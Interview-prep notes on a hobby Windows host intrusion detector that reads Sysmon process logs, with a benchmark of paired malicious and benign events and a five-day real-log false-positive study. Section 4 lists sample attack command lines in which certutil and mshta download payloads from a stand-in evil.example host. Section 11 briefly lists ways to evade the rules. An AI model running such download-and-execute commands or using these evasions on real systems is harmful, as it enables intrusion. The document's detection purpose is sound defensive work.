# Interview Prep: Host Intrusion Detector

Prep notes for explaining this project in an interview. These are likely questions, each with a talking-point answer in my own voice. The goal is to show I understand **what the project is, why I built it, how it's designed, and what I learned**. I don't need to recite code details.

> Tip: don't memorize the answers word for word. Learn the **bold key phrases** and say the rest naturally.

---

## 0. The 30-second and 2-minute pitches

**30 seconds**
> I built a small host intrusion detection tool for Windows. It reads **Sysmon** logs, which record every process that starts along with its full command line and parent process, and flags suspicious behavior like encoded PowerShell, Word launching a shell, or built-in Windows tools like `certutil` downloading a payload. I scored it against a hand-labeled benchmark where every malicious event has a **benign twin that uses the same program**, so a rule can't pass just by matching a filename. Then I ran it on five days of real logs from my own workstation to find out what false positives look like in practice.

**2 minutes**
> Most detection tools ask you to trust that the rules work. I wanted to check mine, so I wrote the answer key first: pairs of malicious and benign events using the same binary. For example, `certutil -urlcache` downloading a payload versus `certutil -verify` checking a certificate. Then I scored the detector on precision, recall and F1. It got 1.00 across the board, but I'm clear about what that means: 16 cases I wrote myself shows the rules do what I designed, not that they'd catch real attackers.
>
> The more interesting part was the real-world test. I ran it on five days of my own Sysmon logs, 38,000 events. No attacks, as expected, but I traced every alert to its cause. The biggest source of noise was **my own AI coding assistant**, which launches PowerShell with hidden windows, policy bypass and Base64-encoded commands, exactly what the rule looks for. I built an allowlist to suppress known-good activity, and I found that allowlists **break when software updates**, which taught me how to design them to fail safe.
>
> I came up with the idea and the design, and I used Claude Code to build it. It's the sibling of my LLM Vulnerability Scanner project and uses the same philosophy: build the scoring first and don't trust a detector until it's been checked against known answers.

---

## 1. Project purpose & motivation

**Q: What does this project do?**
A Windows host intrusion detector. It reads Sysmon event logs, runs six detection rules, and reports suspicious process activity with a severity and a MITRE ATT&CK technique ID. It also has a benchmark mode that scores the rules against labeled data.

**Q: Why did you build it?**
Two reasons: (1) endpoint logs are what SOC analysts read most of the day, and I wanted hands-on experience with them. (2) I wanted to test detection rules **rigorously**, not just write them and hope they work, the same philosophy as my vulnerability scanner project.

**Q: Why endpoint logs instead of network traffic?**
Network capture is the usual student project. Endpoint telemetry shows things the network can't: full command lines, parent/child process trees, which program started which. The hard part is knowing normal Windows behavior well enough that a rule doesn't fire on it, and that is the real skill in detection engineering.

**Q: What is a HIDS?**
Host-based Intrusion Detection System. It watches activity on a single machine for signs of compromise. A network IDS watches traffic, and the two complement each other.

**Q: Who is it for?**
It's a learning and demonstration project, not a production tool. The value is in the method: labeled benchmark pairs, narrow rules, and measuring false positives on real data.

**Q: Is it a production tool?**
No, and I say so up front. Six rules, one machine, Windows only, a 16-event benchmark. It shows I understand how detection rules are built and validated, not that it replaces an EDR.

---

## 2. Key concepts (be ready to define these)

**Q: What is Sysmon?**
System Monitor, a free Microsoft Sysinternals driver and service. It logs detailed security events to the Windows Event Log, far beyond Windows' defaults: process creation with full command lines, network connections, file and registry activity. A config file controls what gets logged. I used the community SwiftOnSecurity config.

**Q: What is Sysmon Event ID 1?**
Process Create. It's logged every time a process starts and records the image path, full command line, **parent process**, user and hashes. Most of my rules read this one event type.

**Q: What is the parent/child process tree and why does it matter?**
Every process is started by another. `explorer.exe → WINWORD.EXE → powershell.exe` shows *how* something came to run, which often matters more than *what* ran. Word starting PowerShell is almost never legitimate.

**Q: What is MITRE ATT&CK?**
A public catalog of how real attackers operate, built from incident reports. It has tactics (the goal), techniques (the method, like `T1053`), and sub-techniques (`T1053.005`). Each of my findings carries a technique ID, so it points to a public standard instead of a label I invented.

**Q: What are LOLBins?**
"Living off the land binaries": legitimate, Microsoft-signed programs that ship with Windows and can be abused, such as `certutil`, `mshta`, `rundll32`, `regsvr32` and `bitsadmin`. Attackers like them because they're already installed, trusted, and blend in with admin activity.

**Q: What is encoded PowerShell?**
PowerShell accepts `-EncodedCommand` followed by a Base64 string, so the real command doesn't appear in plain text in logs. Legitimate software rarely needs it. Malware uses it constantly, often with `-NoProfile`, `-WindowStyle Hidden` and `-ExecutionPolicy Bypass`.

**Q: What is a macro-dropper chain?**
A phishing email delivers an Office document with a macro. The user clicks "Enable Content", the macro launches a shell, and the shell downloads the real malware. On the host that looks like `WINWORD.EXE → powershell.exe`.

**Q: What is persistence, and why scheduled tasks?**
Persistence is any mechanism that lets malware survive a reboot. Scheduled tasks are one of the most common ones, which is why I flag `schtasks /create` (and the native Windows event 4698, "a scheduled task was created").

**Q: Explain precision, recall and F1 here.**
- **Precision:** when it alerts, how often is it right? (Low precision means alert fatigue.)
- **Recall:** of the real attacks, how many did it catch? (Low recall means blind spots.)
- **F1:** high only if both are.

---

## 3. Architecture & design

**Q: Walk me through how it works end to end.**
1. A **collector** reads events from a live Sysmon channel, an exported `.evtx` file, or a JSON test fixture.
2. Each is converted to one standard `Event` format.
3. Six **rules** each look at an event and return a finding or nothing.
4. The **scorer** groups findings by process and sums severities into a risk score.
5. An optional **allowlist** suppresses known-good activity.
6. The CLI prints the results, or runs the benchmark.

**Q: What was the build order and why?**
Same discipline as my other project: (1) define one event format, (2) write the labeled benchmark pairs, (3) write the scorer, (4) **only then** write the rules, (5) read live logs last. I wanted a way to check the rules before writing them.

**Q: Why a standard `Event` format?**
So rules don't care where an event came from. A JSON fixture and a live Sysmon log produce the same object, which means the rules were tested on realistic data before I ever touched a real log. Missing fields are empty strings, not `None`, so rules never need null checks.

**Q: Why use `wevtutil` instead of a Python library?**
`wevtutil` ships with Windows, so the tool has **zero dependencies** beyond the standard library. The only thing a user has to install is Sysmon itself.

**Q: Why are the rules stateless?**
Sysmon's process-create event already includes the **parent's** image and command line, so "Word started PowerShell" can be decided from a single event. That keeps each rule simple and testable. The tradeoff is that the tool can't link events across time, which I list as the main roadmap item.

**Q: How do you make sure rules aren't just keyword matches?**
Every rule checks a **second condition**, not just a name:

| Rule | Also requires |
|---|---|
| `OFFICE_SPAWNED_SHELL` | The child is a shell or script engine, not just any child (Word starts `splwow64.exe` every time you print) |
| `LOLBIN_DOWNLOAD` | A download indicator (a URL, `-urlcache`, `DownloadString`) so `certutil -verify` is left alone |
| `SCHEDULED_TASK_CREATED` | `/create`, not `/query` |
| `ENCODED_POWERSHELL` | Specific flags like `-enc`, hidden window, or policy bypass |

**Q: Why severity as 3 / 6 / 8 / 10?**
The scorer **adds severities** per process, which only makes sense if every rule uses the same scale. Coarse fixed values stop rules from inventing their own numbers.

**Q: Why sum findings per process?**
A process tripping three rules is more worrying than one tripping a single rule. Summing ranks which process an analyst should look at first.

**Q: What does the `credaudit_bridge` do?**
It runs my separate credential-auditor project through its `--json` command-line output and converts its findings into the same 3/6/8/10 scale. The two projects are connected only through the CLI, not a Python import, so either can change without breaking the other.

**Q: How is it extensible?**
New rule: write a function that takes an `Event` and returns a finding, append it to a list, and add a malicious/benign pair to the benchmark. New event source: a function returning events. New Sysmon event ID: a parsing branch plus a rule reading `event.extra`.

---

## 4. Benchmark methodology (be strongest here)

**Q: How did you evaluate the detector?**
Against a hand-labeled corpus of 16 synthetic Sysmon events: 8 malicious, 8 benign. Each malicious event is paired with a **benign twin that uses the same binary or the same parent**.

**Q: Give examples of the pairs.**
- `certutil -urlcache -f http://evil.example/payload.exe` vs. `certutil -verify C:\certs\client.cer`
- `mshta.exe http://evil.example/payload.hta` vs. `mshta.exe` opening a local vendor help file
- `WINWORD.EXE → powershell.exe` downloading a payload vs. `WINWORD.EXE → splwow64.exe` (printing)
- `chrome.exe → cmd.exe` running a downloaded file vs. `chrome.exe → chrome.exe --type=gpu-process`
- `schtasks /create` vs. `schtasks /query`

**Q: Why benign twins?**
A rule that just matches "certutil.exe" or "WINWORD started something" would score perfectly on malicious cases but fail on the twins. Twins force the rule to check the **behavior**, not the program name.

**Q: What is `wrong_rule` and why does it exist?**
Each malicious case names the rule it's meant to trigger. A single event can trip several rules. For example, `WINWORD → powershell -EncodedCommand` fires both `OFFICE_SPAWNED_SHELL` and `ENCODED_POWERSHELL`. If `OFFICE_SPAWNED_SHELL` broke by accident, `ENCODED_POWERSHELL` would still fire and the score would stay 1.00 with a hidden bug. Checking that the **expected** rule fired catches that.

**Q: Any other safeguards in the scorer?**
It reads the fixture twice (once for labels, once to build events) and pairs them up by position. If the two lists ever got out of step, labels would silently shift and the last case would drop, giving a wrong score with no error. So it checks the lengths match and raises an error if not, and there's a test for it.

**Q: What does 1.00 / 1.00 / 1.00 mean?**
Honestly: the rules work as I designed them on cases I wrote. It does **not** show they would catch real attackers or stay quiet on a busy production network. I tested false positives separately on real logs, but recall against real attacks is still unmeasured.

**Q: Isn't it circular to write both the rules and the test cases?**
Yes, that's the main weakness, and I say so. The real-log scan partly addresses it by testing the rules on data I didn't write, but only for false positives. I'd improve it with attack data from a public dataset or a simulation tool like Atomic Red Team (my suggestion for next steps, not something I've done).

---

## 5. Real-world scan: results and lessons (best stories)

**Q: What did you do on real data?**
I installed Sysmon on my dev workstation and scanned five days of logs: **38,060 events, 13,609 process creates**. No attacks were present (confirmed malicious: 0). I traced every alert to its cause.

**Q: What fired?**

| Finding | Count | Cause | Outcome |
|---|---|---|---|
| `ENCODED_POWERSHELL` from Claude Code | 52 | Switched from `powershell.exe` to `pwsh.exe` (PowerShell 7), so my allowlist stopped matching | Allowlist gap, **fixed** |
| `ENCODED_POWERSHELL` from VS Code updater | 1 | Update changed the quoting of one command | Allowlist gap, **fixed** |
| `EXEC_FROM_TEMP`, throwaway venv | 30 | An earlier AI-agent session built a virtualenv in Temp | Expected, **left in** |
| `EXEC_FROM_TEMP`, installer | 1 | I opened an installer from Downloads | Correct on behavior, benign intent, **left in** |

**Q: Why did you leave two findings in instead of suppressing them?**
Because suppressing them would have required allowlisting by path alone, and Temp and Downloads are user-writable. An attacker can drop a file there too, so an entry like that would hide real malware. The rule is Low severity, so those findings collapse into a line of output, which is acceptable noise.

**Q: What was the most surprising thing?**
**The noisiest PowerShell user on my machine was an AI coding agent.** 70 of the 77 suppressed findings were Claude Code's own shell calls. It uses the same hidden-window, policy-bypass, Base64-encoded flags the rule looks for. On developer machines, coding agents are now a real source of detection noise that looks a lot like an attack.

**Q: What did you learn about allowlists?**
They **break when software updates**. An entry describes one known-good command exactly, so a small change stops it matching. The key design choice is that this fails **safe**: a drifted entry causes an extra alert, not a hidden attack. I also made the report print how many findings each entry suppressed, so an entry that normally hides dozens and suddenly hides zero stands out as probably drifted.

**Q: How did you make the allowlist safe?**
- **Full match, not search.** A known-good command with something appended to it no longer matches, so an attacker can't tack a payload onto an allowed command.
- **Path-restricted trust.** `pwsh.exe` is trusted only from its normal install folders, so a `pwsh.exe` in `C:\Users\Public\` is still flagged. There's a test for it.
- **Strict loading.** Unknown keys are rejected and every entry needs a matcher, so a typo can't become an entry that silently matches everything.
- **Transparency.** The report counts what each entry hid.

**Q: Did the real scan test recall?**
No. Five quiet days on one machine says nothing about whether it would catch a real attack. It tests false positives only.

---

## 6. Rules in more depth

**Q: Walk me through the six rules.**

| Rule | What it catches | ATT&CK | Severity |
|---|---|---|---|
| `ENCODED_POWERSHELL` | PowerShell with encoded or evasive flags | T1059.001 | High |
| `OFFICE_SPAWNED_SHELL` | Office app launching a shell (macro chain) | T1566.001 | Critical |
| `BROWSER_SPAWNED_SHELL` | Browser launching a shell (drive-by) | T1189 | High |
| `SCHEDULED_TASK_CREATED` | New scheduled task (persistence) | T1053.005 | Medium |
| `LOLBIN_DOWNLOAD` | certutil/mshta/rundll32/regsvr32/bitsadmin with a download indicator | T1105 | High |
| `EXEC_FROM_TEMP` | Program running from Temp or Downloads | T1204 | Low |

**Q: Why is `OFFICE_SPAWNED_SHELL` Critical but `EXEC_FROM_TEMP` Low?**
Severity reflects how strongly the behavior indicates compromise and how rarely it happens legitimately. Word spawning PowerShell almost never has an innocent explanation. Running something from Downloads happens all the time (installers), so on its own it's a weak signal.

**Q: Why does `LOLBIN_DOWNLOAD` report T1105 instead of the specific LOLBin techniques?**
What the rule detects is the **download itself** (Ingress Tool Transfer). The specific regsvr32 and BITS techniques describe how, but the common observable is the download.

**Q: What can the rules miss?**
- `LOLBIN_DOWNLOAD` is a plain text match, so a LOLBin pulling from a network share (`\\server\share\...`) has no indicator and is missed.
- It only checks five LOLBins, so `Start-BitsTransfer` typed straight into PowerShell is out of scope.
- Attackers can obfuscate or rename binaries.
- Each rule sees one event at a time.

**Q: What does the scheduled task rule look at?**
Two sources: Windows Security event 4698 (which needs the "Audit Other Object Access" policy enabled), or a Sysmon process-create for `schtasks.exe` with `/create` in the command line. The second works even without that audit policy.

---

## 7. Testing & engineering practices

**Q: How did you test it?**
65 tests, standard library only, CI on Linux and Windows across Python 3.10, 3.12 and 3.13, with the benchmark as its own CI step.

**Q: How do you test rules?**
One malicious and one benign event per rule. The benign twin must **not** fire, which is what stops a rule from passing by being too broad.

**Q: How do you test the Windows-specific log collection without Sysmon?**
The `wevtutil` call is mocked, and parsing is tested against captured sample XML. That keeps the one hard-to-fake part (a live Sysmon install) behind the collector so nothing else depends on it.

**Q: Any interesting parsing issues?**
Sysmon writes timestamps with 9-digit fractional seconds and a `Z`, but Python 3.10's `datetime.fromisoformat` only accepts 3 or 6 digits. I trim to 6 digits and convert `Z` to `+00:00`. Also, `wevtutil` prints bare `<Event>` blocks with no root element, so I split on `</Event>` and re-add it.

**Q: How does it handle bad data?**
One corrupt event is skipped and the scan continues. Errors like "not on Windows" or "access denied" become a clear message ("is Sysmon installed? try an elevated terminal") instead of a traceback.

---

## 8. Working with AI / Claude Code (expect this one)

**Q: How did you build this? How much did you write yourself?**
> I came up with the idea, the design and the evaluation approach. I used **Claude Code** to implement it. My role was to direct, review and verify. For example, I decided to write the benchmark pairs first, to make rules check a second condition, and to leave two noisy findings visible instead of hiding them.

**Q: How do you know the AI-written code is correct?**
The same way the project treats detectors: I don't take it on trust. There are 65 tests, a benchmark with benign twins, and the real-log scan, which surfaced problems the synthetic tests couldn't.

**Q: Is there any irony in the AI being the noisiest user in your logs?**
Yes, and it's one of my favorite findings. I used an AI coding assistant to build a detector, and the assistant's own PowerShell calls were the main false-positive source. It looks exactly like the behavior the rule targets, which is a real challenge for endpoint detection on developer machines.

**Q: Could you extend this without the AI?**
I understand the structure well enough to: a rule is a function from an event to a finding, new rules need a benchmark pair, and the allowlist is a JSON file. I can explain what each rule detects and why.

---

## 9. Limitations & honest caveats (say these proactively)

- **Small, self-written corpus.** 16 events I wrote. Note the 8 malicious cases cover six rules (two rules have two cases each), so it isn't strictly one per rule.
- **No state across events.** It can't connect "program started from Downloads" with "that program created a scheduled task seconds later."
- **Recall untested on real attacks.** The real-log scan had no attacks in it.
- **One machine, five days.** The tuning may not carry over to other environments.
- **Plain-text matching** for download indicators, so network shares and unusual wrappers are missed.
- **Windows and Sysmon only.**
- **The allowlist is maintenance.** It needs checking after software updates.

> Naming limitations unprompted comes across as rigor, not weakness.

---

## 10. Roadmap / "What's next?"

**Q: Where would you take this next?**
1. **Correlate related events.** Today each rule forgets its event. A downloaded program (Low) that then creates a scheduled task (Medium) is really one High alert: a downloaded program making itself survive reboots. This needs a short-lived memory of recent findings and a check on whether a new event's parent was just flagged. The benchmark would need multi-event cases.
2. **Test recall on real attack data**, such as a public dataset or attack simulation.
3. **An LLM pass.** A local model reading a process's full command line and parent chain, scored on the **same benchmark**, mirroring my vulnerability scanner project.
4. **Rescan periodically** to catch allowlist drift, and add the Security log (event 4698) to the export.

**Q: How would correlation work in practice?**
Group events by process lineage. When a finding fires, store it with a timestamp for a window of, say, a minute. When a new event arrives whose parent process was recently flagged, raise a combined finding with a higher severity. The existing finding format wouldn't need to change.

**Q: Why would you test an LLM here?**
Rules match exact patterns. An LLM could reason about a command line it hasn't seen before, such as an unusual obfuscation, and might catch evasions the rules miss. But as my other project showed, it would likely add false positives, so I'd score it on the same benchmark before trusting it.

---

## 11. Curveball / follow-up questions

**Q: Why not just use an EDR or Sigma rules?**
An EDR is the production answer. This project is about understanding how rules are built and **validated**. Sigma is a good format for sharing rules, and converting mine to Sigma would be a natural next step.

**Q: How would an attacker evade your rules?**
Rename a LOLBin, obfuscate flags (PowerShell accepts abbreviations and odd casing), use a network share instead of a URL, avoid spawning a shell from Office by using an in-process technique, or stay under the one-event-at-a-time view. That's an argument for event correlation and for layered defenses.

**Q: How would this scale to a fleet of machines?**
Forward Sysmon logs to a central collector (a SIEM), run the rules centrally, and keep a per-environment allowlist. The one-event-in, finding-out design parallelizes easily.

**Q: What would you do if this fired in a real SOC?**
Look at the full process tree (what started it, what it started), check the user and the time, look at the hash and signing status, check for network activity from the same process, and see whether the same pattern appears on other hosts. Then decide whether to contain the machine.

**Q: Why is false-positive handling such a big deal in security?**
Alert fatigue. If a tool cries wolf, analysts ignore it and miss the real one. That's why my rules are narrow, the allowlist is exact, and the report shows what was suppressed.

**Q: How does this connect to your vulnerability scanner project?**
Same philosophy applied to a different domain: build the answer key and the scorer first, then the detector, and test on data you didn't write. The scanner asks "does an LLM find bugs rules miss?" and this one asks "do my detection rules stay quiet on normal activity and fire on attacks?"

**Q: One-sentence summary of what you learned?**
"A detection rule is only as good as its false-positive behavior, and the way to know that is to test it against realistic data, not just the attacks it was written for."

---

## Quick-reference cheat sheet

| Topic | Remember |
|---|---|
| What | Windows HIDS: reads Sysmon logs, six rules, benchmark and real-log tested |
| Data source | Sysmon Event ID 1 (process create) plus Security 4698; read with `wevtutil`, zero dependencies |
| Core principle | Write the answer key and scorer first; every malicious case has a benign twin |
| Rules | Encoded PowerShell, Office/browser spawning shell, scheduled task, LOLBin download, exec from Temp |
| Narrow on purpose | Each rule checks a second condition, not just a program name |
| Benchmark | 16 events (8 pairs); 1.00/1.00/1.00; `wrong_rule` check catches the wrong rule firing |
| Real scan | 38,060 events, 5 days, 0 malicious; 2 allowlist gaps fixed, 2 findings left in |
| Best story | The AI coding agent was the noisiest PowerShell user; allowlists drift when software updates |
| Allowlist design | Full-match, path-restricted, strict loading, reports what it hid, fails safe |
| Honest caveats | Self-written corpus, no recall data on real attacks, no cross-event state |
| Next step | Correlate related events; test an LLM on the same benchmark |
| My role | Idea, design, methodology, verification; Claude Code did the implementation |
